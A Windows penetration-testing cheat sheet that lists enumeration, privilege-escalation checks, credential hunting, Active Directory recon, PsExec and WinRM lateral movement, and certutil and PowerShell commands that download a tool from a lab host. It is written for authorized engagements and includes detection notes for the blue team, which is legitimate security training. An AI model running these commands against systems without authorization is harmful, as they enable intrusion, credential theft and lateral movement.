# Windows Red Team Commands

Commands a penetration tester uses on Windows during an **authorized** engagement or lab.
The goal is to understand what an attacker could see and do, then report it.

> Run these only in a lab or in an approved scope. Many of these actions are logged, which is
> exactly what the blue team needs to see.

Shells used below: **cmd** (`cmd.exe`) and **PowerShell** (`powershell.exe`).

---

## 1. Know where you are (situational awareness)

### `whoami /all`
- **What it does:** Shows your username, group memberships, security identifier (SID), and privileges.
- **Use case:** First command after getting a shell: "Who am I and what can I do?"
- **Example:** `whoami /all`
- **Explain:** Look for groups like `BUILTIN\Administrators` and privileges like `SeImpersonatePrivilege`
  (a common escalation path). `Mandatory Label\High Mandatory Level` means an elevated process.

### `whoami /priv`
- **What it does:** Lists only the privileges your token holds, and whether each is enabled.
- **Example:** `whoami /priv`
- **Explain:** `SeDebugPrivilege`, `SeBackupPrivilege`, `SeImpersonatePrivilege`, and `SeAssignPrimaryTokenPrivilege`
  are high-impact if enabled. Report them as findings.

### `systeminfo`
- **What it does:** OS version, build number, install date, hotfixes (patches), domain, and network cards.
- **Use case:** Match the OS build to known missing patches (for example with `Windows-Exploit-Suggester`).
- **Example:** `systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"Domain" /C:"Hotfix"`
- **Explain:** `findstr /B` = match at line start, `/C:` = literal text to match. Filters the output.

### `hostname` and `echo %USERDOMAIN%`
- **What it does:** Shows machine name and the domain (or workgroup) it belongs to.
- **Example:** `echo %COMPUTERNAME% %USERDOMAIN%`
- **Explain:** If `USERDOMAIN` is not the computer name, the host is domain-joined - AD recon is possible.

---

## 2. Users and groups

### `net user`
- **What it does:** Lists local user accounts.
- **Example:** `net user`
- **Explain:** Look for enabled accounts you did not expect, or old service accounts.

### `net user <name> /domain`
- **What it does:** Shows details of a domain account (password policy, last logon, group memberships).
- **Example:** `net user svc_backup /domain`
- **Explain:** Useful to see if a service account has a password that never expires.

### `net localgroup administrators`
- **What it does:** Lists members of the local Administrators group.
- **Use case:** Finding over-privileged users is a standard finding.
- **Example:** `net localgroup administrators`
- **Explain:** Anyone unexpected here is a risk. Report it.

### `net group "Domain Admins" /domain`
- **What it does:** Lists Domain Admins (the highest AD privilege group).
- **Example:** `net group "Domain Admins" /domain`
- **Explain:** Quotes are needed because the group name has a space.

### PowerShell: local users and group members
- **Example:** `Get-LocalUser | Select Name, Enabled, LastLogon` and `Get-LocalGroupMember -Group "Administrators"`
- **Explain:** `Select` picks columns. `LastLogon` shows if an account is actually used.

---

## 3. Network enumeration

### `ipconfig /all`
- **What it does:** Full network configuration: IPs, gateways, DNS servers, DHCP.
- **Example:** `ipconfig /all`
- **Explain:** Multiple network cards (dual-homed hosts) can reach other networks. These are pivot points.

### `route print`
- **What it does:** Shows the routing table.
- **Example:** `route print`
- **Explain:** Routes to internal ranges (e.g. `10.10.0.0`) show networks the box can reach.

### `netstat -ano`
- **What it does:** Connections and listening ports with PIDs.
- **Example:** `netstat -ano | findstr LISTENING`
- **Explain:** Services listening only on 127.0.0.1 are reachable locally - often a pivot target.

### `arp -a`
- **What it does:** Devices recently seen on the local network.
- **Example:** `arp -a`
- **Explain:** Lists neighbours that may be other targets in scope.

### Shares: `net view` and `Get-SmbShare`
- **Example:** `net view \\10.0.0.15` and `Get-SmbShare`
- **Explain:** Lists shared folders. Look for `C$`, `ADMIN$` (admin only) and custom shares that
  are readable by "Everyone".

---

## 4. Processes and services

### `tasklist /svc`
- **What it does:** Running processes and the services hosted in each process.
- **Example:** `tasklist /svc`
- **Explain:** `svchost.exe` entries list the services inside it, so you can map services to processes.

### `Get-Process` and owner
- **Example:** `Get-CimInstance Win32_Process | Select Name, ProcessId, CommandLine`
- **Explain:** `CommandLine` often reveals passwords or script paths passed on the command line.

### Services with unquoted paths (privilege escalation check)
- **Example:** `Get-CimInstance Win32_Service | Where-Object { $_.PathName -match ' ' -and $_.PathName -notmatch '^"' -and $_.PathName -notmatch '^C:\\Windows' } | Select-Object Name, PathName`
- **Explain:** Services whose path has spaces and no quotes can sometimes be hijacked if a
  folder in the path is writable. Report the path and the permissions (`icacls "C:\path"`).

### Writable service binaries
- **Example:** `icacls "C:\Program Files\VulnApp\service.exe"`
- **Explain:** `(F)` = full control, `(M)` = modify. If `Users` or `Everyone` has `(M)` or `(F)`, the
  service is a serious finding.

---

## 5. Scheduled tasks and registry checks (escalation)

### `schtasks /query /fo LIST /v`
- **What it does:** Lists all scheduled tasks with run-as user and command.
- **Example:** `schtasks /query /fo LIST /v | findstr /i "TaskName Run As User Task To Run"`
- **Explain:** Tasks that run as SYSTEM with a writable script are an escalation path.

### AlwaysInstallElevated check (misconfiguration)
- **Example:** `reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` and the same for `HKLM`
- **Explain:** If **both** are set to `1`, any user can install MSI packages as SYSTEM. This is a real,
  reportable misconfiguration.

### Stored credentials (read-only check)
- **Example:** `cmdkey /list`
- **Explain:** Shows saved credentials for the current user. Report if saved domain admin creds exist.
  Do not record actual passwords in reports; redact them.

### Search for files with passwords
- **Example:** `findstr /si password *.txt *.xml *.config *.ini`
- **Explain:** `/s` recurse subfolders, `/i` ignore case. Common source of leaked credentials in
  config files, scripts, and unattend files.

---

## 6. Active Directory recon (authorized domain environments)

### `nltest /dclist:corp.local`
- **What it does:** Lists the domain controllers for a domain.
- **Example:** `nltest /dclist:corp.local`
- **Explain:** Domain controllers are the most sensitive hosts. Map them first.

### `nltest /domain_trusts`
- **Example:** `nltest /domain_trusts`
- **Explain:** Lists trust relationships to other domains. Trusts can be an escalation path.

### PowerShell AD module (RSAT / Windows Server)
- **Example:** `Get-ADUser -Filter * -Properties PasswordNeverExpires, LastLogonDate | Select Name, PasswordNeverExpires, LastLogonDate`
- **Explain:** Lists domain users, with a flag for passwords that never expire and last logon time.

### Kerberoasting candidates (SPN accounts) - read-only listing
- **Example:** `Get-ADUser -Filter {ServicePrincipalName -ne "$null"} -Properties ServicePrincipalName | Select Name, ServicePrincipalName`
- **Explain:** Accounts with an SPN are service accounts. Weak passwords on them are a common AD finding.
  Report the risk; do not request or crack tickets outside your approved scope.

### BloodHound (attack-path mapping, authorized use)
- **What it does:** Collects AD relationships with a collector (for example SharpHound) and shows
  shortest attack paths to Domain Admin on a graph.
- **Use case:** Blue and red teams both use it to find excessive permissions.
- **Example:** `SharpHound.exe -c All --zipfilename lab-bh.zip`
- **Explain:** `-c All` collects all data types. Collection itself is noisy and logged; run only with
  approval.

---

## 7. Remote access and lateral movement (LAB ONLY unless authorized)

### WinRM / PowerShell remoting
- **Example:** `Enter-PSSession -ComputerName WS01`
- **Explain:** Opens a remote PowerShell session. Requires WinRM enabled and permission. Blue team can
  detect it by Event ID 4648 and WinRM logs.

### Remote Desktop (RDP) check
- **Example:** `Test-NetConnection -ComputerName 10.0.0.20 -Port 3389`
- **Explain:** Confirms RDP is reachable. Exposed RDP to the internet is a high-severity finding.

### PsExec (Sysinternals, LAB ONLY)
- **Example:** `PsExec64.exe \\WS01 -u lab\labadmin -p ******** cmd`
- **Explain:** Runs a command on a remote host over SMB. Very noisy; service creation is logged (Event ID 7045).
  Use only in labs. Never type real passwords into a command you will save in notes.

---

## 8. File transfer (LOLBins)

Living-off-the-land binaries are built-in Windows tools attackers abuse. Blue teams watch for them.

### `certutil` download
- **Example:** `certutil -urlcache -split -f https://lab.local/tool.exe C:\Users\Public\tool.exe`
- **Explain:** `-urlcache -split -f` downloads a file. Many EDR tools alert on this.

### PowerShell download
- **Example:** `Invoke-WebRequest -Uri https://lab.local/tool.exe -OutFile C:\Users\Public\tool.exe`
- **Explain:** Built-in download. Logged by PowerShell Script Block logging (Event ID 4104).

### SMB copy
- **Example:** `copy \\fileserver\share\tool.exe C:\Users\Public\`
- **Explain:** Copies from a network share. Requires read permission on the share.

---

## 9. Reporting tips for red teamers

- Record the **command, time, host, user, and output** for each finding.
- Redact passwords and hashes in screenshots and notes.
- Map each finding to a fix: *"Remove the unquoted service path, quote the path, and restrict folder
  write permissions."*
- Rate severity with a standard (CVSS) and say how you confirmed it.
